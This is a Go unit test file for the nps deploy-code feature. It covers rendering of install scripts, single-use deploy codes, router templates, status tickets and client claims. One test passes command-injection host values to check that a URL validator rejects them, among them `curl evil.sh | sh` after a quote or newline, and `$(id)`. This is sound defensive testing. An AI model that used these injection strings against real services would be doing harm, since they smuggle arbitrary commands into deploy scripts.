package controllers

import (
	"encoding/json"
	"net/http"
	"net/http/httptest"
	"net/url"
	"strings"
	"testing"
	"time"

	"ehang.io/nps/lib/file"
	"ehang.io/nps/lib/version"
	"github.com/astaxie/beego"
)

func TestRenderDeployScriptReplacesPlaceholders(t *testing.T) {
	script := renderDeployScript("https://nps.example.com", "npsd_testcode")
	for _, marker := range []string{
		`SERVER="https://nps.example.com"`,
		`CODE="npsd_testcode"`,
		`REPO="` + version.GitHubRepository + `"`,
		`VERSION="` + version.ProductVersion() + `"`,
		`https://github.com/$REPO/releases/download/v$VERSION`,
		`https://gh-proxy.com/`,
		`https://ghproxy.net/`,
		`--proto '=https' --proto-redir '=https'`,
		`HTTP ${PROBE_CODE:-unknown}`,
		`#!/usr/bin/env bash`,
		`linux_${ARCH}_client.tar.gz`,
		`/deploy/$CODE/claim`,
		`--data-urlencode "hostname=$HOSTNAME_VALUE"`,
		`systemctl`,
		`rc-service`,
		`procd`,
		`-service_name="$SERVICE_NAME"`,
		`systemctl is-active`,
		`install.log`,
	} {
		if !strings.Contains(script, marker) {
			t.Fatalf("deploy script misses %q", marker)
		}
	}
	for _, placeholder := range []string{"__SERVER__", "__CODE__", "__REPO__", "__VERSION__"} {
		if strings.Contains(script, placeholder) {
			t.Fatalf("deploy script still contains placeholder %s", placeholder)
		}
	}
}

func TestDeployCommandsByDevice(t *testing.T) {
	for device, shell := range map[string]string{"": "sudo bash", file.DeployLinux: "sudo bash", file.DeployRouter: "sh -s --"} {
		cmd := deployCommandFor("https://example.org", "npsd_test", device)
		if cmd != "curl -fsSL https://example.org/deploy/npsd_test.sh | "+shell {
			t.Fatalf("unexpected command for %q: %s", device, cmd)
		}
	}
}

func TestDeployRouterRecoveryWithoutCode(t *testing.T) {
	db := useClientPermissionTestDb(t)
	defer setDeployTestConfig(t)()
	plain, err := file.GenerateDeployCode()
	if err != nil {
		t.Fatal(err)
	}
	code := &file.DeployCode{DeviceType: file.DeployRouter, CodeHash: file.HashDeployCode(plain), MaxUses: 1}
	if err := db.NewDeployCode(code); err != nil {
		t.Fatal(err)
	}
	get := func(name string, want int) string {
		t.Helper()
		r := httptest.NewRequest(http.MethodGet, "https://example.org/deploy/"+name+".sh", nil)
		w := httptest.NewRecorder()
		NewDeployHandler().ServeHTTP(w, r)
		if w.Code != want {
			t.Fatalf("unexpected status: %d", w.Code)
		}
		return w.Body.String()
	}
	script := get(plain, 200)
	for _, marker := range []string{
		"#!/bin/sh",
		"https://example.org/deploy/" + plain + "/claim",
		`repo="` + version.GitHubRepository + `"`,
		`release="` + version.ProductVersion() + `"`,
		`https://github.com/$repo/releases/download/v$release`,
		`checksums.txt`,
		`https://gh-proxy.com/`,
		`https://ghproxy.net/`,
		`xiaomi,redmi-router-ac2100`,
		`xiaomi,redmi-router-ax6s`,
		`phicomm,k3`,
		`bcm53xx/generic`,
		`mediatek/mt7622`,
		`tar -xzOf "$work/package" npc > "$stage/npc"`,
		`rm -f "$work/package"`,
		`if version=$("$stage/npc" -version); then`,
		`arm_cortex-a9`,
		`arm_v7`,
		`arm64`,
		`mipsle`,
		"uninstall",
		"sha256sum",
		"attach",
		"client-id",
	} {
		if !strings.Contains(script, marker) {
			t.Fatalf("router template missing %s", marker)
		}
	}
	if strings.Contains(script, "https://www.52o.xyz/npc/") {
		t.Fatal("router template still downloads the fixed test package")
	}
	for _, removed := range []string{"max_binary_bytes", "19 MiB", "超过 19", "linux_mipsle_client.tar.gz\")"} {
		if strings.Contains(script, removed) {
			t.Fatalf("router template still contains obsolete limit or fixed asset %q", removed)
		}
	}
	for _, placeholder := range []string{"__CLAIM_URL__", "__DEPLOY_REF__", "__REPO__", "__VERSION__"} {
		if strings.Contains(script, placeholder) {
			t.Fatalf("router template left placeholder %s", placeholder)
		}
	}
	if code.UsedCount != 0 {
		t.Fatal("template render consumed a use or left a placeholder")
	}
	if _, err := db.ConsumeDeployCode(code.Id, time.Now()); err != nil {
		t.Fatal(err)
	}
	exhaustedRequest := httptest.NewRequest(http.MethodGet, "https://example.org/deploy/"+plain+".sh", nil)
	exhaustedRecorder := httptest.NewRecorder()
	NewDeployHandler().ServeHTTP(exhaustedRecorder, exhaustedRequest)
	if exhaustedRecorder.Code != http.StatusGone || strings.Contains(exhaustedRecorder.Body.String(), plain) {
		t.Fatal("exhausted router code must not serve a script")
	}
	recoveryRequest := httptest.NewRequest(http.MethodGet, "https://example.org/deploy/router-uninstall.sh", nil)
	recoveryRecorder := httptest.NewRecorder()
	NewDeployHandler().ServeHTTP(recoveryRecorder, recoveryRequest)
	if recoveryRecorder.Code != http.StatusNotFound ||
		strings.Contains(recoveryRecorder.Body.String(), "#!/bin/sh") ||
		strings.Contains(recoveryRecorder.Body.String(), "attach") ||
		strings.Contains(recoveryRecorder.Body.String(), "uninstall") {
		t.Fatal("fixed uncredentialed uninstall endpoint must not be served")
	}
}

func TestDeployRouterUnavailableCodeGetsNoScript(t *testing.T) {
	db := useClientPermissionTestDb(t)
	defer setDeployTestConfig(t)()
	now := time.Now()
	cases := []struct {
		name  string
		dirty func(*file.DeployCode)
	}{
		{"expired", func(c *file.DeployCode) { c.ExpiresAt = now.Add(-time.Hour).Format("2006-01-02 15:04:05") }},
		{"revoked", func(c *file.DeployCode) { c.Revoked = true }},
		{"used-up", func(c *file.DeployCode) { c.MaxUses = 1; c.UsedCount = 1 }},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			plain, err := file.GenerateDeployCode()
			if err != nil {
				t.Fatal(err)
			}
			code := &file.DeployCode{DeviceType: file.DeployRouter, CodeHash: file.HashDeployCode(plain)}
			if err := db.NewDeployCode(code); err != nil {
				t.Fatal(err)
			}
			tc.dirty(code)
			req := httptest.NewRequest(http.MethodGet, "https://example.org/deploy/"+plain+".sh", nil)
			w := httptest.NewRecorder()
			NewDeployHandler().ServeHTTP(w, req)
			body := w.Body.String()
			if w.Code != http.StatusGone || strings.Contains(body, "#!/bin/sh") || strings.Contains(body, "attach") || strings.Contains(body, "uninstall") {
				t.Fatalf("unavailable code served a script (%d): %q", w.Code, body)
			}
		})
	}
}

func TestDeployRouterStatusTicket(t *testing.T) {
	defer setDeployTestConfig(t)()
	now := time.Now().Unix()
	ticket := routerStatusTicket(98765, now+120)
	for _, tc := range []struct {
		token  string
		status int
	}{
		{ticket, 200}, {"", 404}, {ticket + "x", 404},
		{strings.Replace(ticket, "98765.", "98766.", 1), 404},
		{routerStatusTicket(98765, now-1), 404},
	} {
		req := httptest.NewRequest(http.MethodPost, "/deploy/router-status", strings.NewReader("ticket="+tc.token))
		req.Header.Set("Content-Type", "application/x-www-form-urlencoded")
		w := httptest.NewRecorder()
		NewDeployHandler().ServeHTTP(w, req)
		if w.Code != tc.status || (tc.status == 200 && w.Body.String() != "pending") {
			t.Fatalf("unexpected status %d: %q", w.Code, w.Body.String())
		}
	}
}

func TestDeployBaseURLRejectsShellMetacharacters(t *testing.T) {
	for _, host := range []string{
		`nps.example.com:8080`,
		`10.0.0.5`,
		`[2001:db8::1]:8443`,
	} {
		if _, err := deployBaseURL("https", host); err != nil {
			t.Fatalf("deployBaseURL rejected valid host %q: %v", host, err)
		}
	}
	for _, host := range []string{
		``,
		`nps.example.com"; curl evil.sh | sh; "`,
		"nps.example.com\ncurl evil.sh | sh",
		`nps.example.com/evil`,
		`$(id)`,
	} {
		if got, err := deployBaseURL("http", host); err == nil {
			t.Fatalf("deployBaseURL accepted unsafe host %q as %q", host, got)
		}
	}
}

func TestDeployHandlerServesScriptAndClaimsClient(t *testing.T) {
	utils := useClientPermissionTestDb(t)
	utils.JsonDb.Users.Store(5, &file.User{Id: 5, UserName: "alice", Status: true})

	restore := setDeployTestConfig(t)
	defer restore()

	plain, err := file.GenerateDeployCode()
	if err != nil {
		t.Fatal(err)
	}
	code := &file.DeployCode{
		UserId:    5,
		Remark:    "办公室",
		CodeHash:  file.HashDeployCode(plain),
		MaxUses:   1,
		CreatedAt: time.Now().Format("2006-01-02 15:04:05"),
	}
	if err := utils.NewDeployCode(code); err != nil {
		t.Fatal(err)
	}

	handler := NewDeployHandler()
	scriptRequest := httptest.NewRequest(http.MethodGet, "http://console.test/deploy/"+plain+".sh", nil)
	scriptRecorder := httptest.NewRecorder()
	handler.ServeHTTP(scriptRecorder, scriptRequest)
	if scriptRecorder.Code != http.StatusOK {
		t.Fatalf("script endpoint returned %d: %s", scriptRecorder.Code, scriptRecorder.Body.String())
	}
	body := scriptRecorder.Body.String()
	if !strings.Contains(body, `CODE="`+plain+`"`) || !strings.Contains(body, `SERVER="http://console.test"`) {
		t.Fatalf("script endpoint returned unexpected body: %s", body[:min(len(body), 200)])
	}

	form := url.Values{"hostname": {"edge-01"}, "os": {"linux"}, "arch": {"amd64"}}
	claimRequest := httptest.NewRequest(http.MethodPost, "http://console.test/deploy/"+plain+"/claim", strings.NewReader(form.Encode()))
	claimRequest.Header.Set("Content-Type", "application/x-www-form-urlencoded")
	claimRecorder := httptest.NewRecorder()
	handler.ServeHTTP(claimRecorder, claimRequest)
	if claimRecorder.Code != http.StatusOK {
		t.Fatalf("claim endpoint returned %d: %s", claimRecorder.Code, claimRecorder.Body.String())
	}
	var claim struct {
		Status   int    `json:"status"`
		Server   string `json:"server"`
		VKey     string `json:"vkey"`
		ClientID int    `json:"client_id"`
	}
	if err := json.Unmarshal(claimRecorder.Body.Bytes(), &claim); err != nil {
		t.Fatalf("decode claim response: %v", err)
	}
	if claim.Status != 1 || claim.Server == "" || claim.VKey == "" || claim.ClientID <= 0 {
		t.Fatalf("unexpected claim response: %s", claimRecorder.Body.String())
	}
	client, err := utils.GetClient(claim.ClientID)
	if err != nil {
		t.Fatalf("claimed client was not created: %v", err)
	}
	client.RLock()
	remark, owner, vkey := client.Remark, client.UserId, client.VerifyKey
	client.RUnlock()
	if remark != "🔴办公室_edge-01" || owner != 5 || vkey != claim.VKey {
		t.Fatalf("claimed client mismatch: remark=%q owner=%d vkey=%q", remark, owner, vkey)
	}

	secondRequest := httptest.NewRequest(http.MethodPost, "http://console.test/deploy/"+plain+"/claim", strings.NewReader(form.Encode()))
	secondRequest.Header.Set("Content-Type", "application/x-www-form-urlencoded")
	secondRecorder := httptest.NewRecorder()
	handler.ServeHTTP(secondRecorder, secondRequest)
	if secondRecorder.Code == http.StatusOK {
		t.Fatal("second claim must be rejected once the single use is spent")
	}
}

func TestDeployClaimThroughBeego(t *testing.T) {
	db := useClientPermissionTestDb(t)
	defer setDeployTestConfig(t)()
	router := beego.NewControllerRegister()
	router.Handler("/deploy", NewDeployHandler(), true)
	const form = "application/x-www-form-urlencoded"
	for _, tc := range []struct{ remark, contentType, body, want string }{
		{"", form, "hostname=edge-01&os=linux&arch=amd64", "🔴edge-01"},
		{"办公室", form, "hostname=XiaoQiang&os=linux&arch=mipsle", "🔴办公室_XiaoQiang"},
		{"", form, "os=linux", "🔴自动部署客户端"},
		{"", "application/json", `{"hostname":"json-host"}`, "🔴json-host"},
	} {
		plain, err := file.GenerateDeployCode()
		if err != nil {
			t.Fatal(err)
		}
		if err := db.NewDeployCode(&file.DeployCode{CodeHash: file.HashDeployCode(plain), Remark: tc.remark}); err != nil {
			t.Fatal(err)
		}
		req := httptest.NewRequest(http.MethodPost, "http://console.test/deploy/"+plain+"/claim?hostname=ignored", strings.NewReader(tc.body))
		req.Header.Set("Content-Type", tc.contentType)
		w := httptest.NewRecorder()
		router.ServeHTTP(w, req)
		var result deployClaimResponse
		if w.Code != http.StatusOK || json.Unmarshal(w.Body.Bytes(), &result) != nil || result.Remark != tc.want {
			t.Fatalf("status %d, remark %q, want %q", w.Code, result.Remark, tc.want)
		}
		client, err := db.GetClient(result.ClientID)
		if err != nil || client.Remark != tc.want {
			t.Fatalf("client %d: expected saved remark %q, err=%v", result.ClientID, tc.want, err)
		}
	}
}

func TestDeployCodeRemarkCombinesRemarkAndHostname(t *testing.T) {
	cases := []struct {
		name     string
		remark   string
		hostname string
		want     string
	}{
		{"remark and hostname", "办公室", "edge-01", "🔴办公室_edge-01"},
		{"hostname only", "", "edge-01", "🔴edge-01"},
		{"remark only", "办公室", "", "🔴办公室"},
		{"neither", "", "", "🔴自动部署客户端"},
		{"hostname sanitized", "", "  edge\t01 ", "🔴edge 01"},
		{"long remark keeps hostname", strings.Repeat("办", deployCodeMaxRemarkRunes), "edge-01", "🔴" + strings.Repeat("办", deployCodeMaxRemarkRunes-2-len("edge-01")) + "_edge-01"},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			code := &file.DeployCode{Remark: tc.remark}
			if got := deployCodeRemark(code, tc.hostname); got != tc.want {
				t.Fatalf("deployCodeRemark(%q,%q) = %q, want %q", tc.remark, tc.hostname, got, tc.want)
			}
		})
	}
}

func TestDeployHandlerRejectsUnknownCode(t *testing.T) {
	useClientPermissionTestDb(t)
	restore := setDeployTestConfig(t)
	defer restore()

	handler := NewDeployHandler()
	request := httptest.NewRequest(http.MethodGet, "http://console.test/deploy/npsd_missing.sh", nil)
	recorder := httptest.NewRecorder()
	handler.ServeHTTP(recorder, request)
	if recorder.Code != http.StatusNotFound {
		t.Fatalf("unknown deploy code returned %d", recorder.Code)
	}
}

func setDeployTestConfig(t *testing.T) func() {
	t.Helper()
	keys := []string{"auth_crypt_key", "auth_key", "bridge_port", "bridge_type", "bridge_tcp_show", "deploy_code_enabled"}
	previous := make(map[string]string, len(keys))
	for _, key := range keys {
		previous[key] = beego.AppConfig.String(key)
	}
	_ = beego.AppConfig.Set("auth_crypt_key", "deploy-code-test-key")
	_ = beego.AppConfig.Set("auth_key", "deploy-code-test-key")
	_ = beego.AppConfig.Set("bridge_port", "18024")
	_ = beego.AppConfig.Set("bridge_type", "tcp")
	_ = beego.AppConfig.Set("bridge_tcp_show", "true")
	_ = beego.AppConfig.Set("deploy_code_enabled", "true")
	return func() {
		for key, value := range previous {
			_ = beego.AppConfig.Set(key, value)
		}
	}
}
